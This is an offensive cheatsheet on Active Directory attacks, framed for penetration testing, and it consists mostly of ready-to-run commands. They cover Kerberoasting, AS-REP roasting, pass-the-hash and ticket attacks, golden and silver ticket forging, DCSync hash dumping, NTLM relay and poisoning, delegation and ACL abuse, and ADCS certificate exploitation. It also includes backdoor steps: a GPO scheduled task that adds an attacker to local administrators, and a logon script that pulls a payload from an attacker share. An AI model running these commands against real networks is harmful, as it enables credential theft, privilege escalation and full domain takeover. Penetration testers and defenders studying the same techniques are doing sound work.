# Active Directory Attacks

> Active Directory (AD) is Microsoft's directory service used by over 95% of Fortune 500 companies. Its complexity and centralized authentication model make it the primary target in internal network penetration tests. Compromising AD typically grants access to all domain-joined systems, sensitive data, and can enable persistence across the entire enterprise. This cheatsheet covers reconnaissance through domain dominance.

## Summary

* [Tools](#tools)
* [Reconnaissance](#reconnaissance)
    * [LDAP Enumeration](#ldap-enumeration)
    * [BloodHound Collection](#bloodhound-collection)
    * [SPN Enumeration](#spn-enumeration)
    * [PowerView Enumeration](#powerview-enumeration)
* [Kerberoasting](#kerberoasting)
* [AS-REP Roasting](#as-rep-roasting)
* [Pass-the-Hash](#pass-the-hash)
* [Pass-the-Ticket](#pass-the-ticket)
* [Overpass-the-Hash](#overpass-the-hash)
* [Silver Ticket](#silver-ticket)
* [Golden Ticket](#golden-ticket)
* [DCSync](#dcsync)
* [NTLM Relay Attacks](#ntlm-relay-attacks)
* [LLMNR / NBT-NS Poisoning](#llmnr--nbt-ns-poisoning)
* [Delegation Attacks](#delegation-attacks)
    * [Unconstrained Delegation](#unconstrained-delegation)
    * [Constrained Delegation](#constrained-delegation)
    * [Resource-Based Constrained Delegation (RBCD)](#resource-based-constrained-delegation-rbcd)
* [ACL Abuse](#acl-abuse)
    * [GenericAll](#genericall)
    * [GenericWrite](#genericwrite)
    * [WriteDACL](#writedacl)
    * [ForceChangePassword](#forcechangepassword)
    * [WriteOwner](#writeowner)
* [Group Policy Exploitation](#group-policy-exploitation)
* [AD Certificate Services (ADCS) Abuse](#ad-certificate-services-adcs-abuse)
    * [ESC1 - Misconfigured Certificate Templates](#esc1---misconfigured-certificate-templates)
    * [ESC2 - Any Purpose EKU](#esc2---any-purpose-eku)
    * [ESC3 - Enrollment Agent Templates](#esc3---enrollment-agent-templates)
    * [ESC4 - Vulnerable Template ACL](#esc4---vulnerable-template-acl)
    * [ESC6 - EDITF_ATTRIBUTESUBJECTALTNAME2](#esc6---editf_attributesubjectaltname2)
    * [ESC7 - Vulnerable CA ACL](#esc7---vulnerable-ca-acl)
    * [ESC8 - NTLM Relay to ADCS HTTP Endpoints](#esc8---ntlm-relay-to-adcs-http-endpoints)
    * [Certifried (CVE-2022-26923)](#certifried-cve-2022-26923)
* [Domain Trust Attacks](#domain-trust-attacks)
* [Forest Trust Abuse](#forest-trust-abuse)
* [MITRE ATT&CK Mapping](#mitre-attck-mapping)
* [References](#references)

## Tools

| Tool | Description |
|------|-------------|
| [BloodHound](https://github.com/BloodHoundAD/BloodHound) | AD relationship visualizer and attack path finder |
| [SharpHound](https://github.com/BloodHoundAD/SharpHound) | BloodHound data collector (.NET) |
| [BloodHound.py](https://github.com/dirkjanm/BloodHound.py) | Python-based BloodHound ingestor (remote, no domain join needed) |
| [Impacket](https://github.com/fortra/impacket) | Python collection for working with network protocols (secretsdump, GetNPUsers, GetUserSPNs, ntlmrelayx, smbclient, wmiexec, psexec, dcomexec) |
| [Rubeus](https://github.com/GhostPack/Rubeus) | Kerberos interaction and abuse toolkit (.NET) |
| [Mimikatz](https://github.com/gentilkiwi/mimikatz) | Credential extraction, pass-the-hash, ticket forging |
| [NetExec (nxc)](https://github.com/Pennyw0rth/NetExec) | Network execution tool (successor to CrackMapExec) |
| [CrackMapExec](https://github.com/byt3bl33d3r/CrackMapExec) | Swiss army knife for AD pentesting (deprecated, use NetExec) |
| [Certipy](https://github.com/ly4k/Certipy) | ADCS enumeration and exploitation |
| [PowerView](https://github.com/PowerShellMafia/PowerSploit/tree/master/Recon) | PowerShell AD reconnaissance |
| [ADCSKiller](https://github.com/grimlockx/ADCSKiller) | Automated ADCS exploitation |
| [Responder](https://github.com/lgandx/Responder) | LLMNR/NBT-NS/MDNS poisoner |
| [mitm6](https://github.com/dirkjanm/mitm6) | IPv6 DNS takeover for NTLM relay |
| [PetitPotam](https://github.com/topotam/PetitPotam) | Coerce NTLM authentication via MS-EFSRPC |
| [Coercer](https://github.com/p0dalirius/Coercer) | Enumerate and exploit Windows authentication coercion methods |
| [Whisker](https://github.com/eladshamir/Whisker) | Shadow Credentials attack tool |
| [PKINITtools](https://github.com/dirkjanm/PKINITtools) | PKINIT Kerberos authentication tools |

## Reconnaissance

### LDAP Enumeration

Enumerate domain users, groups, computers, OUs, and trust relationships via LDAP.

```bash
# Anonymous LDAP bind (if permitted)
ldapsearch -x -H ldap://DC_IP -b "DC=domain,DC=local"

# Authenticated enumeration
ldapsearch -x -H ldap://DC_IP -D "user@domain.local" -w 'Password123' -b "DC=domain,DC=local"

# Enumerate all users
ldapsearch -x -H ldap://DC_IP -D "user@domain.local" -w 'Password123' -b "DC=domain,DC=local" "(objectClass=user)" sAMAccountName description memberOf

# Find users with SPN set (Kerberoastable)
ldapsearch -x -H ldap://DC_IP -D "user@domain.local" -w 'Password123' -b "DC=domain,DC=local" "(&(objectClass=user)(servicePrincipalName=*))" sAMAccountName servicePrincipalName

# Find users with no pre-authentication required (AS-REP Roastable)
ldapsearch -x -H ldap://DC_IP -D "user@domain.local" -w 'Password123' -b "DC=domain,DC=local" "(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))" sAMAccountName

# Enumerate domain trusts
ldapsearch -x -H ldap://DC_IP -D "user@domain.local" -w 'Password123' -b "DC=domain,DC=local" "(objectClass=trustedDomain)"

# Enumerate Group Policy Objects
ldapsearch -x -H ldap://DC_IP -D "user@domain.local" -w 'Password123' -b "DC=domain,DC=local" "(objectClass=groupPolicyContainer)" displayName gPCFileSysPath
```

Using `windapsearch`:

```bash
# Enumerate all users
python3 windapsearch.py -d domain.local --dc-ip DC_IP -u user@domain.local -p 'Password123' --users

# Enumerate privileged users
python3 windapsearch.py -d domain.local --dc-ip DC_IP -u user@domain.local -p 'Password123' --da --privileged-users

# Enumerate computers
python3 windapsearch.py -d domain.local --dc-ip DC_IP -u user@domain.local -p 'Password123' --computers
```

### BloodHound Collection

```bash
# SharpHound (.NET collector) - all collection methods
.\SharpHound.exe -c All --zipfilename bloodhound_data.zip

# SharpHound - stealthy collection (no session enumeration)
.\SharpHound.exe -c DCOnly --zipfilename bloodhound_data.zip

# BloodHound.py (remote, from Linux)
bloodhound-python -u user -p 'Password123' -d domain.local -ns DC_IP -c All

# bloodhound-python with NTLM hash
bloodhound-python -u user --hashes :NTHASH -d domain.local -ns DC_IP -c All

# BloodHound CE (Community Edition) queries - find shortest path to Domain Admin
MATCH (u:User),(g:Group {name:"DOMAIN ADMINS@DOMAIN.LOCAL"}) MATCH p=shortestPath((u)-[*1..]->(g)) RETURN p

# Find Kerberoastable users with path to DA
MATCH (u:User {hasspn:true}),(g:Group {name:"DOMAIN ADMINS@DOMAIN.LOCAL"}) MATCH p=shortestPath((u)-[*1..]->(g)) RETURN p
```

### SPN Enumeration

```bash
# Impacket - enumerate SPNs
impacket-GetUserSPNs domain.local/user:Password123 -dc-ip DC_IP

# PowerShell
setspn -T domain.local -Q */*

# PowerView
Get-DomainUser -SPN | select samaccountname,serviceprincipalname
```

### PowerView Enumeration

```powershell
# Import PowerView
Import-Module .\PowerView.ps1

# Domain information
Get-Domain
Get-DomainController

# User enumeration
Get-DomainUser | select samaccountname,description,memberof
Get-DomainUser -AdminCount | select samaccountname

# Group enumeration
Get-DomainGroup -Identity "Domain Admins" -Recurse | select samaccountname
Get-DomainGroupMember -Identity "Domain Admins" -Recurse

# Computer enumeration
Get-DomainComputer | select dnshostname,operatingsystem

# Find shares
Find-DomainShare -CheckShareAccess

# Find ACL abuse paths
Find-InterestingDomainAcl -ResolveGUIDs | ?{$_.IdentityReferenceName -match "targetuser"}

# Find delegation
Get-DomainComputer -Unconstrained | select dnshostname
Get-DomainComputer -TrustedToAuth | select dnshostname,msds-allowedtodelegateto
Get-DomainUser -TrustedToAuth | select samaccountname,msds-allowedtodelegateto
```

## Kerberoasting

Request TGS tickets for service accounts and crack them offline. Any domain user can request tickets for accounts with SPNs set.

```bash
# Impacket - request and save TGS hashes
impacket-GetUserSPNs domain.local/user:Password123 -dc-ip DC_IP -request -outputfile kerberoast.txt

# Target a specific user
impacket-GetUserSPNs domain.local/user:Password123 -dc-ip DC_IP -request-user svc_mssql -outputfile kerberoast.txt

# Rubeus - Kerberoast all SPNs
.\Rubeus.exe kerberoast /outfile:kerberoast.txt

# Rubeus - target specific user, use RC4 downgrade for weaker encryption
.\Rubeus.exe kerberoast /user:svc_mssql /nowrap

# Rubeus - Kerberoast with AES (opsec, avoids RC4 downgrade detection)
.\Rubeus.exe kerberoast /stats
.\Rubeus.exe kerberoast /tgtdeleg /outfile:kerberoast.txt

# Crack with hashcat (mode 13100 for TGS-REP RC4, 19700 for AES256)
hashcat -m 13100 kerberoast.txt /usr/share/wordlists/rockyou.txt
hashcat -m 19700 kerberoast.txt /usr/share/wordlists/rockyou.txt

# Crack with john
john --wordlist=/usr/share/wordlists/rockyou.txt kerberoast.txt
```

## AS-REP Roasting

Target accounts that do not require Kerberos pre-authentication. If `DONT_REQ_PREAUTH` is set, anyone can request an AS-REP and crack the response offline.

```bash
# Impacket - enumerate and roast AS-REP accounts
impacket-GetNPUsers domain.local/user:Password123 -dc-ip DC_IP -request -outputfile asrep.txt

# Without credentials (try username list)
impacket-GetNPUsers domain.local/ -dc-ip DC_IP -usersfile users.txt -no-pass -request -outputfile asrep.txt

# Rubeus
.\Rubeus.exe asreproast /outfile:asrep.txt /format:hashcat

# Crack with hashcat (mode 18200)
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt
```

## Pass-the-Hash

Use NTLM hash directly for authentication without knowing the plaintext password.

```bash
# Impacket - psexec with hash
impacket-psexec domain.local/administrator@TARGET_IP -hashes :NTHASH

# Impacket - wmiexec with hash
impacket-wmiexec domain.local/administrator@TARGET_IP -hashes :NTHASH

# Impacket - smbexec with hash
impacket-smbexec domain.local/administrator@TARGET_IP -hashes :NTHASH

# NetExec - execute commands
nxc smb TARGET_IP -u administrator -H NTHASH -x "whoami"

# NetExec - spray hash across subnet
nxc smb 10.10.10.0/24 -u administrator -H NTHASH

# Mimikatz
sekurlsa::pth /user:administrator /domain:domain.local /ntlm:NTHASH /run:cmd.exe

# xfreerdp with hash
xfreerdp /v:TARGET_IP /u:administrator /pth:NTHASH /d:domain.local
```

## Pass-the-Ticket

Use a stolen Kerberos ticket (TGT or TGS) to authenticate.

```bash
# Export tickets with Mimikatz
sekurlsa::tickets /export

# Inject ticket with Mimikatz
kerberos::ptt ticket.kirbi

# Rubeus - inject ticket
.\Rubeus.exe ptt /ticket:ticket.kirbi

# Impacket - use ccache ticket
export KRB5CCNAME=/path/to/ticket.ccache
impacket-psexec domain.local/administrator@DC01.domain.local -k -no-pass

# Convert between kirbi and ccache
impacket-ticketConverter ticket.kirbi ticket.ccache
impacket-ticketConverter ticket.ccache ticket.kirbi
```

## Overpass-the-Hash

Use an NTLM hash to request a Kerberos TGT, then use that TGT for Kerberos-based authentication (bypasses NTLM restrictions).

```bash
# Rubeus - request TGT with hash
.\Rubeus.exe asktgt /user:administrator /domain:domain.local /rc4:NTHASH /ptt

# Rubeus - request TGT with AES256 key (more opsec)
.\Rubeus.exe asktgt /user:administrator /domain:domain.local /aes256:AES256KEY /ptt /opsec

# Impacket - get TGT
impacket-getTGT domain.local/administrator -hashes :NTHASH -dc-ip DC_IP
export KRB5CCNAME=administrator.ccache
impacket-psexec domain.local/administrator@DC01.domain.local -k -no-pass

# Mimikatz
sekurlsa::pth /user:administrator /domain:domain.local /ntlm:NTHASH /run:"powershell -ep bypass"
# Then use Kerberos auth in the new session
```

## Silver Ticket

Forge a TGS for a specific service using the service account's NTLM hash. No interaction with the DC required.

```bash
# Mimikatz - forge silver ticket
kerberos::golden /sid:S-1-5-21-... /domain:domain.local /target:server.domain.local /service:cifs /rc4:SERVICE_NTLM_HASH /user:administrator /ptt

# Impacket - forge silver ticket
impacket-ticketer -nthash SERVICE_NTLM_HASH -domain-sid S-1-5-21-... -domain domain.local -spn cifs/server.domain.local administrator
export KRB5CCNAME=administrator.ccache
impacket-smbclient domain.local/administrator@server.domain.local -k -no-pass

# Rubeus
.\Rubeus.exe silver /service:cifs/server.domain.local /rc4:SERVICE_NTLM_HASH /sid:S-1-5-21-... /user:administrator /ptt

# Common service SPNs for silver tickets:
# cifs/host   - SMB/file share access
# http/host   - Web services / WinRM
# mssql/host  - SQL Server
# ldap/host   - LDAP operations (DCSync with krbtgt hash)
# host/host   - Scheduled tasks, WMI
```

## Golden Ticket

Forge a TGT using the `krbtgt` NTLM hash. Grants access to any resource in the domain.

```bash
# Mimikatz - forge golden ticket
kerberos::golden /user:administrator /domain:domain.local /sid:S-1-5-21-... /krbtgt:KRBTGT_NTLM_HASH /ptt

# Impacket
impacket-ticketer -nthash KRBTGT_NTLM_HASH -domain-sid S-1-5-21-... -domain domain.local administrator
export KRB5CCNAME=administrator.ccache
impacket-psexec domain.local/administrator@DC01.domain.local -k -no-pass

# Rubeus
.\Rubeus.exe golden /rc4:KRBTGT_NTLM_HASH /sid:S-1-5-21-... /user:administrator /ptt

# Golden ticket with specific groups (RID 512=Domain Admins, 519=Enterprise Admins, 518=Schema Admins)
kerberos::golden /user:fakeadmin /domain:domain.local /sid:S-1-5-21-... /krbtgt:KRBTGT_NTLM_HASH /id:500 /groups:512,519,518 /ptt
```

## DCSync

Replicate credentials from a Domain Controller using the Directory Replication Service (DRS) protocol. Requires `Replicating Directory Changes` and `Replicating Directory Changes All` privileges.

```bash
# Impacket - dump all hashes
impacket-secretsdump domain.local/admin:Password123@DC_IP

# Impacket - dump specific user
impacket-secretsdump domain.local/admin:Password123@DC_IP -just-dc-user krbtgt

# Impacket - dump with hashes
impacket-secretsdump domain.local/admin@DC_IP -hashes :NTHASH -just-dc

# Mimikatz
lsadump::dcsync /domain:domain.local /user:krbtgt
lsadump::dcsync /domain:domain.local /all /csv

# NetExec
nxc smb DC_IP -u admin -p 'Password123' --ntds
nxc smb DC_IP -u admin -H NTHASH --ntds --users
```

## NTLM Relay Attacks

Relay captured NTLM authentication to another service. Requires that SMB signing is not enforced on the target.

```bash
# Check SMB signing across the network
nxc smb 10.10.10.0/24 --gen-relay-list relay_targets.txt

# ntlmrelayx - relay to SMB for command execution
impacket-ntlmrelayx -tf relay_targets.txt -smb2support -c "whoami"

# ntlmrelayx - relay to LDAP for ACL abuse (add computer, RBCD, shadow creds)
impacket-ntlmrelayx -t ldap://DC_IP --escalate-user attacker --delegate-access

# ntlmrelayx - relay to LDAP for shadow credentials
impacket-ntlmrelayx -t ldap://DC_IP --shadow-credentials --shadow-target DC01$

# ntlmrelayx - relay to ADCS web enrollment (ESC8)
impacket-ntlmrelayx -t http://CA_IP/certsrv/certfnsh.asp -smb2support --adcs --template DomainController

# Coerce authentication with PetitPotam
python3 PetitPotam.py LISTENER_IP DC_IP

# Coerce authentication with PrinterBug
python3 dementor.py LISTENER_IP DC_IP -u user -p 'Password123' -d domain.local

# Coercer - enumerate and exploit all coercion methods
python3 Coercer.py coerce -t DC_IP -l LISTENER_IP -u user -p 'Password123' -d domain.local
```

## LLMNR / NBT-NS Poisoning

Poison LLMNR and NBT-NS name resolution queries to capture NTLMv2 hashes.

```bash
# Responder - capture hashes
sudo responder -I eth0 -dwPv

# Responder - force NTLM downgrade to NTLMv1 (easier to crack)
sudo responder -I eth0 --lm --disable-ess

# Crack NTLMv2 hashes
hashcat -m 5600 captured_hashes.txt /usr/share/wordlists/rockyou.txt

# Crack NTLMv1 hashes (or submit to crack.sh)
hashcat -m 5500 captured_hashes.txt /usr/share/wordlists/rockyou.txt

# mitm6 - IPv6 DNS takeover combined with ntlmrelayx
sudo mitm6 -d domain.local
# In another terminal:
impacket-ntlmrelayx -6 -t ldap://DC_IP --delegate-access -wh attacker.domain.local
```

## Delegation Attacks

### Unconstrained Delegation

Servers with unconstrained delegation store the user's TGT in memory. Coerce a DC or privileged user to authenticate to such a server and steal their TGT.

```powershell
# Find unconstrained delegation computers
Get-DomainComputer -Unconstrained | select dnshostname

# Using Rubeus to monitor for incoming TGTs
.\Rubeus.exe monitor /interval:5 /nowrap

# Coerce DC authentication to unconstrained delegation host
# (use PrinterBug or PetitPotam pointing to the UD host)
python3 PetitPotam.py UD_HOST_IP DC_IP

# Extract TGT from Rubeus output and inject
.\Rubeus.exe ptt /ticket:BASE64_TGT
```

### Constrained Delegation

Accounts with constrained delegation can impersonate any user to specific services listed in `msDS-AllowedToDelegateTo`.

```bash
# Find constrained delegation
impacket-findDelegation domain.local/user:Password123 -dc-ip DC_IP

# Impacket - S4U attack chain (request ticket as administrator)
impacket-getST domain.local/svc_account:Password123 -spn cifs/target.domain.local -impersonate administrator -dc-ip DC_IP
export KRB5CCNAME=administrator@cifs_target.domain.local@DOMAIN.LOCAL.ccache
impacket-psexec domain.local/administrator@target.domain.local -k -no-pass

# Rubeus - S4U2self + S4U2proxy
.\Rubeus.exe s4u /user:svc_account /rc4:HASH /impersonateuser:administrator /msdsspn:cifs/target.domain.local /ptt

# Alternate service name abuse (service not in the list but same host)
.\Rubeus.exe s4u /user:svc_account /rc4:HASH /impersonateuser:administrator /msdsspn:cifs/target.domain.local /altservice:http,ldap,host /ptt
```

### Resource-Based Constrained Delegation (RBCD)

If you can write to `msDS-AllowedToActOnBehalfOfOtherIdentity` on a target computer, you can configure RBCD and impersonate any user.

```bash
# Requirements: ability to create a machine account (default: any domain user, MachineAccountQuota > 0)
# or control an existing computer object

# Step 1: Create a machine account
impacket-addcomputer domain.local/user:Password123 -computer-name EVIL$ -computer-pass 'EvilPass123' -dc-ip DC_IP

# Step 2: Configure RBCD on target
impacket-rbcd domain.local/user:Password123 -delegate-from EVIL$ -delegate-to TARGET$ -action write -dc-ip DC_IP

# Step 3: S4U attack using the machine account
impacket-getST domain.local/EVIL$:EvilPass123 -spn cifs/TARGET.domain.local -impersonate administrator -dc-ip DC_IP
export KRB5CCNAME=administrator@cifs_TARGET.domain.local@DOMAIN.LOCAL.ccache
impacket-psexec domain.local/administrator@TARGET.domain.local -k -no-pass

# PowerShell / PowerView alternative
Set-ADComputer TARGET -PrincipalsAllowedToDelegateToAccount EVIL$
```

## ACL Abuse

### GenericAll

Full control over the target object. Can reset passwords, modify group membership, set SPNs, configure RBCD.

```powershell
# On a user: reset password
net user targetuser NewPassword123! /domain

# On a user: targeted Kerberoasting (set SPN then roast)
Set-DomainObject -Identity targetuser -Set @{serviceprincipalname='nonexistent/YOURVALUE'}
.\Rubeus.exe kerberoast /user:targetuser /nowrap
# Clean up
Set-DomainObject -Identity targetuser -Clear serviceprincipalname

# On a group: add yourself
Add-DomainGroupMember -Identity "Domain Admins" -Members attacker

# On a computer: configure RBCD
Set-ADComputer TARGET$ -PrincipalsAllowedToDelegateToAccount EVIL$
```

### GenericWrite

Write to any non-protected attribute of the target. Can set SPN for Kerberoasting, modify `scriptPath` for logon script execution, or write `msDS-KeyCredentialLink` for Shadow Credentials.

```powershell
# Set SPN for Kerberoasting
Set-DomainObject -Identity targetuser -Set @{serviceprincipalname='fake/spn'}

# Set logon script
Set-DomainObject -Identity targetuser -Set @{scriptpath='\\attacker\share\payload.exe'}

# Shadow Credentials attack (write msDS-KeyCredentialLink)
python3 pywhisker.py -d domain.local -u attacker -p 'Password123' --target targetuser --action add --dc-ip DC_IP
# Then use PKINITtools to get TGT
python3 gettgtpkinit.py domain.local/targetuser -cert-pfx generated.pfx -pfx-pass password cert.ccache
python3 getnthash.py domain.local/targetuser -key AS_REP_KEY
```

### WriteDACL

Modify the DACL (access control list) of the target. Grant yourself GenericAll or DCSync rights.

```powershell
# Grant DCSync rights to yourself
Add-DomainObjectAcl -TargetIdentity "DC=domain,DC=local" -PrincipalIdentity attacker -Rights DCSync

# Grant GenericAll on a user
Add-DomainObjectAcl -TargetIdentity targetuser -PrincipalIdentity attacker -Rights All

# Using Impacket dacledit
impacket-dacledit domain.local/attacker:Password123 -action write -rights DCSync -principal attacker -target-dn "DC=domain,DC=local" -dc-ip DC_IP
```

### ForceChangePassword

Reset the target user's password without knowing the current password.

```bash
# PowerView
Set-DomainUserPassword -Identity targetuser -AccountPassword (ConvertTo-SecureString 'NewPassword123!' -AsPlainText -Force)

# net command
net rpc password targetuser 'NewPassword123!' -U domain.local/attacker%Password123 -S DC_IP

# rpcclient
rpcclient -U 'domain.local/attacker%Password123' DC_IP -c "setuserinfo2 targetuser 23 'NewPassword123!'"

# Impacket
impacket-changepasswd domain.local/targetuser@DC_IP -altuser attacker -altpass 'Password123' -newpass 'NewPassword123!'
```

### WriteOwner

Change the owner of the target object, then grant yourself full control.

```powershell
# Take ownership
Set-DomainObjectOwner -Identity targetuser -OwnerIdentity attacker

# Then grant yourself GenericAll via WriteDACL
Add-DomainObjectAcl -TargetIdentity targetuser -PrincipalIdentity attacker -Rights All
```

## Group Policy Exploitation

```powershell
# Enumerate GPOs with PowerView
Get-DomainGPO | select displayname,gpcfilesyspath

# Find GPOs where you have write access
Get-DomainGPO | Get-DomainObjectAcl -ResolveGUIDs | ?{$_.ActiveDirectoryRights -match "WriteProperty|GenericAll|WriteDacl|WriteOwner" -and $_.SecurityIdentifier -match "S-1-5-21-.*-YOUR_RID"}

# SharpGPOAbuse - add local admin
.\SharpGPOAbuse.exe --AddLocalAdmin --UserAccount attacker --GPOName "Vulnerable GPO"

# SharpGPOAbuse - add startup script
.\SharpGPOAbuse.exe --AddComputerScript --ScriptName evil.bat --ScriptContents "net localgroup administrators attacker /add" --GPOName "Vulnerable GPO"

# SharpGPOAbuse - scheduled task
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "Backdoor" --Author "NT AUTHORITY\SYSTEM" --Command "cmd.exe" --Arguments "/c net localgroup administrators attacker /add" --GPOName "Vulnerable GPO"

# Force GPO update on targets
gpupdate /force
```

## AD Certificate Services (ADCS) Abuse

### ESC1 - Misconfigured Certificate Templates

Template allows requestor to specify a Subject Alternative Name (SAN). Enroll as any user including Domain Admins.

```bash
# Enumerate vulnerable templates with Certipy
certipy find -u user@domain.local -p 'Password123' -dc-ip DC_IP -vulnerable

# Request certificate as Domain Admin
certipy req -u user@domain.local -p 'Password123' -ca CA-NAME -target CA_IP -template VulnerableTemplate -upn administrator@domain.local

# Authenticate with the certificate
certipy auth -pfx administrator.pfx -dc-ip DC_IP
```

### ESC2 - Any Purpose EKU

Template has `Any Purpose` EKU or `SubCA` EKU, allowing the certificate to be used for any purpose.

```bash
certipy req -u user@domain.local -p 'Password123' -ca CA-NAME -target CA_IP -template AnyPurposeTemplate
certipy auth -pfx certificate.pfx -dc-ip DC_IP
```

### ESC3 - Enrollment Agent Templates

A template allows enrollment as an Enrollment Agent, which can then enroll on behalf of other users.

```bash
# Step 1: Request enrollment agent certificate
certipy req -u user@domain.local -p 'Password123' -ca CA-NAME -target CA_IP -template EnrollmentAgent

# Step 2: Use enrollment agent cert to request cert on behalf of admin
certipy req -u user@domain.local -p 'Password123' -ca CA-NAME -target CA_IP -template User -on-behalf-of 'domain\administrator' -pfx enrollment_agent.pfx
```

### ESC4 - Vulnerable Template ACL

You have write access to a certificate template. Modify it to be vulnerable to ESC1.

```bash
# Modify template to allow SAN specification
certipy template -u user@domain.local -p 'Password123' -template VulnTemplate -save-old -dc-ip DC_IP

# Now exploit as ESC1
certipy req -u user@domain.local -p 'Password123' -ca CA-NAME -target CA_IP -template VulnTemplate -upn administrator@domain.local

# Restore original template
certipy template -u user@domain.local -p 'Password123' -template VulnTemplate -configuration VulnTemplate.json -dc-ip DC_IP
```

### ESC6 - EDITF_ATTRIBUTESUBJECTALTNAME2

The CA has the `EDITF_ATTRIBUTESUBJECTALTNAME2` flag enabled, allowing SAN specification in any template request.

```bash
# Check if flag is set
certipy find -u user@domain.local -p 'Password123' -dc-ip DC_IP | grep "EDITF_ATTRIBUTESUBJECTALTNAME2"

# Request cert with SAN for any template
certipy req -u user@domain.local -p 'Password123' -ca CA-NAME -target CA_IP -template User -upn administrator@domain.local
```

### ESC7 - Vulnerable CA ACL

You have `ManageCA` or `ManageCertificates` rights on the CA. Enable `EDITF_ATTRIBUTESUBJECTALTNAME2` or approve pending requests.

```bash
# If ManageCA: enable EDITF_ATTRIBUTESUBJECTALTNAME2 (makes all templates ESC6)
certipy ca -u user@domain.local -p 'Password123' -ca CA-NAME -enable-template SubCA -dc-ip DC_IP

# Request a SubCA cert (will be denied)
certipy req -u user@domain.local -p 'Password123' -ca CA-NAME -target CA_IP -template SubCA -upn administrator@domain.local

# If ManageCertificates: approve the pending request
certipy ca -u user@domain.local -p 'Password123' -ca CA-NAME -issue-request REQUEST_ID -dc-ip DC_IP

# Retrieve the issued certificate
certipy req -u user@domain.local -p 'Password123' -ca CA-NAME -target CA_IP -retrieve REQUEST_ID
```

### ESC8 - NTLM Relay to ADCS HTTP Endpoints

The CA web enrollment endpoint (`/certsrv`) accepts NTLM authentication. Relay coerced authentication from a DC.

```bash
# Start ntlmrelayx targeting ADCS web enrollment
impacket-ntlmrelayx -t http://CA_IP/certsrv/certfnsh.asp -smb2support --adcs --template DomainController

# Coerce DC authentication
python3 PetitPotam.py LISTENER_IP DC_IP

# Use the retrieved certificate (Base64 from ntlmrelayx)
certipy auth -pfx dc_cert.pfx -dc-ip DC_IP
# This gives you the DC machine account hash -> DCSync
impacket-secretsdump domain.local/DC01$@DC_IP -hashes :HASH
```

### Certifried (CVE-2022-26923)

Create a machine account and set its `dNSHostName` to match a DC. Request a certificate and authenticate as the DC.

```bash
# Create machine account
impacket-addcomputer domain.local/user:Password123 -computer-name EVIL$ -computer-pass 'EvilPass123' -dc-ip DC_IP

# Change dNSHostName to DC's hostname
python3 certi.py -u user@domain.local -p 'Password123' -dc-ip DC_IP -target EVIL$ -dns DC01.domain.local

# Request machine certificate
certipy req -u 'EVIL$'@domain.local -p 'EvilPass123' -ca CA-NAME -target CA_IP -template Machine

# Authenticate as DC
certipy auth -pfx evil.pfx -dc-ip DC_IP
```

## Domain Trust Attacks

Exploit trust relationships between domains in the same forest.

```bash
# Enumerate trusts
nltest /domain_trusts /all_trusts /v
Get-DomainTrust

# SID History injection with golden ticket (child -> parent domain)
# Get child domain krbtgt hash and parent domain SID
impacket-secretsdump domain.local/admin:Password123@CHILD_DC_IP -just-dc-user krbtgt

# Forge golden ticket with Enterprise Admin SID (S-1-5-21-PARENT_SID-519)
impacket-ticketer -nthash CHILD_KRBTGT_HASH -domain child.domain.local -domain-sid S-1-5-21-CHILD_SID -extra-sid S-1-5-21-PARENT_SID-519 administrator
export KRB5CCNAME=administrator.ccache
impacket-psexec child.domain.local/administrator@PARENT_DC.domain.local -k -no-pass

# Mimikatz - inter-realm golden ticket
kerberos::golden /user:administrator /domain:child.domain.local /sid:S-1-5-21-CHILD_SID /krbtgt:CHILD_KRBTGT_HASH /sids:S-1-5-21-PARENT_SID-519 /ptt
```

## Forest Trust Abuse

```bash
# Enumerate forest trusts
Get-DomainTrust -SearchBase "GC://$($env:USERDNSDOMAIN)"
([System.DirectoryServices.ActiveDirectory.Forest]::GetCurrentForest()).GetAllTrustRelationships()

# Exploit SID filtering bypass (if SID history is not filtered)
# Check trust properties
Get-DomainTrust | ?{$_.TrustAttributes -band 0x40}  # TREAT_AS_EXTERNAL
Get-DomainTrust | ?{$_.TrustAttributes -band 0x20}  # FOREST_TRANSITIVE

# If SID filtering is off (misconfigured), use SID history injection as above
# If SID filtering is on, only RIDs > 1000 are filtered
# Use well-known SIDs (< 1000) in the foreign domain

# Foreign group membership enumeration
Get-DomainForeignGroupMember -Domain target.forest
Get-DomainForeignUser -Domain target.forest

# Shared accounts and trusts often have password reuse
# Try captured credentials across forests
nxc smb FOREIGN_DC_IP -u admin -p 'Password123'
```

## MITRE ATT&CK Mapping

| Technique | ID | Tactic |
|-----------|-----|--------|
| Kerberoasting | T1558.003 | Credential Access |
| AS-REP Roasting | T1558.004 | Credential Access |
| Pass-the-Hash | T1550.002 | Lateral Movement |
| Pass-the-Ticket | T1550.003 | Lateral Movement |
| Golden Ticket | T1558.001 | Credential Access |
| Silver Ticket | T1558.002 | Credential Access |
| DCSync | T1003.006 | Credential Access |
| NTLM Relay | T1557.001 | Credential Access |
| LLMNR/NBT-NS Poisoning | T1557.001 | Credential Access |
| Group Policy Modification | T1484.001 | Defense Evasion |
| Steal/Forge Certificates | T1649 | Credential Access |
| Account Manipulation | T1098 | Persistence |

## References

* [PayloadsAllTheThings - Active Directory Attacks](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Active%20Directory%20Attack.md)
* [The Hacker Recipes - Active Directory](https://www.thehacker.recipes/ad/movement)
* [HackTricks - Active Directory](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/index.html)
* [ired.team - Active Directory](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse)
* [SpecterOps BloodHound Documentation](https://bloodhound.readthedocs.io/)
* [Certipy Documentation](https://github.com/ly4k/Certipy)
* [Will Schroeder - Certified Pre-Owned (ADCS Whitepaper)](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)
* [harmj0y - Kerberoasting Revisited](https://www.harmj0y.net/blog/powershell/kerberoasting-revisited/)
* [Elad Shamir - Wagging the Dog (RBCD)](https://shenaniganslabs.io/2019/01/28/Wagging-the-Dog.html)
* [dirkjanm - Exploiting ADCS (ESC8)](https://dirkjanm.io/ntlm-relaying-to-ad-certificate-services/)
